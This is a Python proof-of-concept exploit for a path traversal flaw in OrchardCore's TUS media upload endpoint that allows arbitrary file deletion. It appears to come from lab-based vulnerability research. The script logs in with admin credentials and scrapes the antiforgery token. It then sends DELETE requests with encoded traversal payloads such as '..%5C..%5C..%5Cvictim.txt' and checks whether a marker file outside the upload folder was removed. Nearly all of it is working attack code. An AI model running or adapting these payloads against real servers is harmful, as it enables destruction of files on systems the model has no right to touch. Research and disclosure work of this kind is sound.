#!/usr/bin/env python3
"""F-001 PoC - OrchardCore TUS uploadId path traversal -> arbitrary file delete.

Local lab only. Requires a running OrchardCore with OrchardCore.Media.Tus
enabled and an account holding ManageMedia.
"""
import http.cookiejar, os, re, sys, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("F001_BASE", "http://127.0.0.1:5099")
LAB = os.environ.get("F001_LAB", r"C:\lab")
TEMP = os.path.join(LAB, "temp", "Default", "TusUploads")
VICTIM = os.path.join(LAB, "victim.txt")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def login(jar, user="admin", password="Password1!"):
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    html = op.open(BASE + "/Login", timeout=60).read().decode("utf-8", "replace")
    m = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', html)
    if not m:
        print("[-] no antiforgery token")
        return False
    data = urllib.parse.urlencode({
        "LoginForm.UserName": user,
        "LoginForm.Password": password,
        "LoginForm.RememberMe": "false",
        "__RequestVerificationToken": m.group(1),
    }).encode()
    nr = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect())
    try:
        r = nr.open(urllib.request.Request(BASE + "/Login", data=data), timeout=60)
        status, loc = r.status, r.headers.get("Location", "")
    except urllib.error.HTTPError as e:
        status, loc = e.code, e.headers.get("Location", "")
    ok = status in (301, 302) and "/Login" not in loc
    print("[*] login status=%s location=%s -> %s" % (status, loc, "OK" if ok else "FAILED"))
    return ok


def tus_delete(jar, file_id):
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    req = urllib.request.Request(BASE + "/api/media/tus/" + file_id, method="DELETE")
    req.add_header("Tus-Resumable", "1.0.0")
    try:
        return op.open(req, timeout=30).status
    except urllib.error.HTTPError as e:
        return e.code


def main():
    os.makedirs(TEMP, exist_ok=True)
    with open(VICTIM, "w") as f:
        f.write("F-001 marker\n")
    jar = http.cookiejar.CookieJar()
    if not login(jar):
        return 2

    payloads = [r"..\..\..\victim.txt", r"..%5C..%5C..%5Cvictim.txt", "..%2F..%2F..%2Fvictim.txt"]
    for p in payloads:
        status = tus_delete(jar, p)
        exists = os.path.exists(VICTIM)
        print("[*] DELETE %-30s -> %s | victim exists: %s" % (p, status, exists))
        if not exists:
            print("[+] CONFIRMED: arbitrary file deleted via TUS uploadId traversal")
            return 0
        with open(VICTIM, "w") as f:
            f.write("F-001 marker\n")
    print("[-] not confirmed")
    return 1


if __name__ == "__main__":
    sys.exit(main())